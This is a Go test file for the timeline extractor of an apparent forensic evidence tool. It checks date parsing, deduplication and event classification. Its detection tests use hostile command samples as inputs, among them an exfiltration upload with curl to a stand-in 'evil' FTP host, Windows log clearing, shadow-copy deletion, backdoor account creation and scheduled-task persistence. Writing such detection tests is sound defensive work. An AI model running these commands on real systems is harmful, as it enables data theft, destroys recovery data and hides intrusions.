package timeline

import (
	"context"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/armorking/sepia/internal/evidence"
)

func extractText(t *testing.T, text string, doc evidence.Document, opts Options) []evidence.Event {
	t.Helper()
	chunk := evidence.Chunk{ChunkID: "doc:1:0001", DocID: "doc", Text: text}
	return Extract(context.Background(), chunk, doc, opts)
}

func TestAmbiguousDateEmitsTwoCandidates(t *testing.T) {
	evs := extractText(t, "03/04/2026 failed login from 10.0.0.1", evidence.Document{}, Options{})
	if len(evs) != 2 {
		t.Fatalf("want 2 events, got %d", len(evs))
	}
	seen := map[string]bool{}
	for _, e := range evs {
		seen[e.DateStart.UTC().Format("2006-01-02")] = true
		if e.Confidence != 0.5 {
			t.Fatalf("confidence %v want 0.5", e.Confidence)
		}
		if e.EventType != "auth_failure" {
			t.Fatalf("type %s", e.EventType)
		}
		if len(e.Provenance) == 0 {
			t.Fatal("missing provenance")
		}
	}
	if !seen["2026-03-04"] || !seen["2026-04-03"] {
		t.Fatalf("dates %v", seen)
	}
}

func TestAmbiguousResolvedBySibling(t *testing.T) {
	evs := extractText(t, "03/04/2026 failed login\n13/04/2026 failed login", evidence.Document{}, Options{})
	var march, april3, april13 int
	for _, e := range evs {
		switch e.DateStart.UTC().Format("2006-01-02") {
		case "2026-03-04":
			march++
		case "2026-04-03":
			april3++
		case "2026-04-13":
			april13++
		}
		if e.DateStart.Equal(time.Date(2026, 4, 3, 0, 0, 0, 0, time.UTC)) && e.Confidence != 1 {
			t.Fatalf("resolved confidence %v", e.Confidence)
		}
	}
	if march != 0 || april3 == 0 || april13 == 0 {
		t.Fatalf("march=%d april3=%d april13=%d n=%d", march, april3, april13, len(evs))
	}
}

func TestSyslogYearInference(t *testing.T) {
	doc := evidence.Document{ModTime: time.Date(2026, 8, 1, 0, 0, 0, 0, time.UTC), SourcePath: "var/log/auth.log"}
	evs := extractText(t, "Mar  4 15:04:05 failed password for root", doc, Options{})
	if len(evs) == 0 {
		t.Fatal("no events")
	}
	found := false
	for _, e := range evs {
		if e.DateStart.Year() != 2026 || e.DateStart.Month() != time.March || e.DateStart.Day() != 4 {
			continue
		}
		found = true
		ok := false
		for _, p := range e.Provenance {
			if p.YearInferred {
				ok = true
			}
		}
		if !ok {
			t.Fatal("year_inferred missing")
		}
	}
	if !found {
		t.Fatalf("missing syslog event: %+v", evs)
	}
}

func TestTZSourceAlwaysSet(t *testing.T) {
	texts := []string{
		"2026-03-04T15:04:05Z failed login",
		"2026-03-04T15:04:05 failed login",
		"13/04/2026 file deleted",
		"Mar  4 15:04:05 wevtutil cl security",
		"March 4, 2026 process created",
	}
	doc := evidence.Document{ModTime: time.Date(2026, 6, 1, 0, 0, 0, 0, time.UTC)}
	for _, text := range texts {
		evs := extractText(t, text, doc, Options{})
		if len(evs) == 0 {
			t.Fatalf("no events for %q", text)
		}
		for _, e := range evs {
			if e.TZSource == "" {
				t.Fatalf("empty tz_source for %q", text)
			}
			if len(e.Provenance) == 0 {
				t.Fatalf("empty provenance for %q", text)
			}
		}
	}
}

func TestEventIDIdempotent(t *testing.T) {
	doc := evidence.Document{ModTime: time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)}
	text := "2026-03-04T15:04:05Z failed login"
	a := extractText(t, text, doc, Options{})
	b := extractText(t, text, doc, Options{})
	if len(a) == 0 || len(a) != len(b) {
		t.Fatalf("len a=%d b=%d", len(a), len(b))
	}
	for i := range a {
		if a[i].EventID != b[i].EventID {
			t.Fatalf("id mismatch %s vs %s", a[i].EventID, b[i].EventID)
		}
		if a[i].EventID != evidence.EventID(a[i].ChunkID, a[i].Provenance[0].RuleID, a[i].EventType, a[i].DateStart) {
			t.Fatal("EventID formula")
		}
	}
	tl := New(evidence.FixedClock{T: time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)})
	tl.Add(a...)
	tl.Add(b...)
	got, err := tl.Query(context.Background(), TimelineQuery{})
	if err != nil || len(got) != len(a) {
		t.Fatalf("dedup Query=%d err=%v", len(got), err)
	}
}

func TestEventTypeMatchers(t *testing.T) {
	cases := []struct {
		name string
		fn   func(evctx) bool
		pos  string
		neg  string
	}{
		{"auth_failure", matchesAuthFailure, "failed password for root", "accepted password for root"},
		{"file_delete", matchesFileDelete, "file deleted C:\\temp\\x", "file created C:\\temp\\x"},
		{"log_clear", matchesLogClear, "wevtutil cl security", "failed password"},
		{"persistence", matchesPersistence, `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "failed password"},
		{"exfil", matchesExfilHint, "curl -T secrets.dat ftp://evil", "failed password"},
		{"encryption", matchesEncryptionArtifact, "vssadmin delete shadows /all", "failed password"},
		{"lateral", matchesLateralMovement, "psexec \\\\host cmd", "failed password"},
		{"auth_success", matchesAuthSuccess, "accepted password for alice", "failed password"},
		{"process_exec", matchesProcessExec, "process created cmd.exe /c whoami", "failed password"},
		{"file_create", matchesFileCreate, "file created payload.exe", "failed password"},
		{"file_modify", matchesFileModify, "file modified hosts", "failed password"},
		{"service", matchesServiceInstall, "service installed evil", "failed password"},
		{"sched", matchesScheduledTask, "schtasks /create /tn backdoor", "failed password"},
		{"registry", matchesRegistryPersist, "registry persist run key", "failed password"},
		{"net", matchesNetConnection, "outbound connection to 1.2.3.4", "failed password"},
		{"staging", matchesDataStaging, "data staging copied to /tmp/out.7z", "failed password"},
		{"ransom", matchesRansomNote, "your files have been locked", "failed password"},
		{"account", matchesAccountCreated, "net user /add attacker", "failed password"},
		{"priv", matchesPrivilegeEscalation, "eventid 4672 special privileges", "failed password"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if !tc.fn(newEvctx(tc.pos)) {
				t.Fatalf("positive missed: %s", tc.pos)
			}
			if tc.fn(newEvctx(tc.neg)) {
				t.Fatalf("negative hit: %s", tc.neg)
			}
		})
	}
}

func TestExtractCancelledAndFallback(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if evs := Extract(ctx, evidence.Chunk{Text: "2026-01-01 hi", ChunkID: "c"}, evidence.Document{}, Options{}); evs != nil {
		t.Fatalf("cancelled: %v", evs)
	}
	evs := extractText(t, "2026-03-04T00:00:00Z nothing special here", evidence.Document{}, Options{})
	if len(evs) != 1 || evs[0].EventType != "document_reference" {
		t.Fatalf("fallback %+v", evs)
	}
	if evs := extractText(t, "no dates at all failed login", evidence.Document{}, Options{}); len(evs) != 0 {
		t.Fatalf("no dates: %+v", evs)
	}
}

type stubClassifier struct {
	labels []evidence.Label
	err    error
	id     string
}

func (s stubClassifier) ModelID() string { return s.id }
func (s stubClassifier) Labels() []string {
	out := make([]string, len(s.labels))
	for i, l := range s.labels {
		out[i] = l.Name
	}
	return out
}
func (s stubClassifier) Classify(context.Context, []string) ([]evidence.Label, error) {
	return s.labels, s.err
}

type stubTagger struct {
	ents [][]evidence.Entity
	err  error
}

func (s stubTagger) ModelID() string { return "tag" }
func (s stubTagger) Tag(context.Context, []string) ([][]evidence.Entity, error) {
	return s.ents, s.err
}

func TestClassifierAndTagger(t *testing.T) {
	opts := Options{
		Classifier: stubClassifier{id: "clf", labels: []evidence.Label{{Name: "encryption", Confidence: 0.9}, {Name: "other", Confidence: 0.1}}},
		Tagger:     stubTagger{ents: [][]evidence.Entity{{{Type: "user", Value: "root", Norm: "root"}}}},
	}
	evs := extractText(t, "2026-03-04T00:00:00Z narrative prose without rules", evidence.Document{}, opts)
	if len(evs) != 1 {
		t.Fatalf("n=%d", len(evs))
	}
	if evs[0].EventType != "encryption" || evs[0].Confidence > 0.6 || evs[0].Provenance[0].Kind != "model" {
		t.Fatalf("%+v", evs[0])
	}
	if len(evs[0].Entities) == 0 || evs[0].Entities[len(evs[0].Entities)-1].Norm != "root" {
		t.Fatalf("entities %+v", evs[0].Entities)
	}
	opts.Classifier = stubClassifier{err: errors.New("boom")}
	opts.Tagger = stubTagger{err: errors.New("boom")}
	evs = extractText(t, "2026-03-04T00:00:00Z still narrative", evidence.Document{}, opts)
	if len(evs) != 1 || evs[0].EventType != "document_reference" {
		t.Fatalf("classifier fail fallback %+v", evs)
	}
}

func TestExcerptAndEntities(t *testing.T) {
	long := strings.Repeat("x", 300)
	text := "line1\n2026-03-04T00:00:00Z failed login from 8.8.8.8 " + long + "\nline3"
	evs := extractText(t, text, evidence.Document{}, Options{})
	if len(evs) == 0 || !strings.Contains(evs[0].Summary, "failed login") {
		t.Fatalf("excerpt %+v", evs)
	}
	if len(evs[0].Summary) > 240 {
		t.Fatalf("clip %d", len(evs[0].Summary))
	}
	foundIP := false
	for _, e := range evs[0].Entities {
		if e.Norm == "8.8.8.8" {
			foundIP = true
		}
	}
	if !foundIP {
		t.Fatalf("ip %+v", evs[0].Entities)
	}
}

func TestSchemaSQL(t *testing.T) {
	for _, idx := range []string{"idx_ev_start", "idx_ev_type", "idx_ev_doc", "idx_ev_entity"} {
		if !strings.Contains(SchemaSQL, idx) {
			t.Fatalf("missing %s", idx)
		}
	}
}

func TestEvaluateEventTypesTable(t *testing.T) {
	hits := EvaluateEventTypes(newEvctx("failed password and file deleted"))
	if len(hits) < 2 {
		t.Fatalf("hits %v", hits)
	}
}
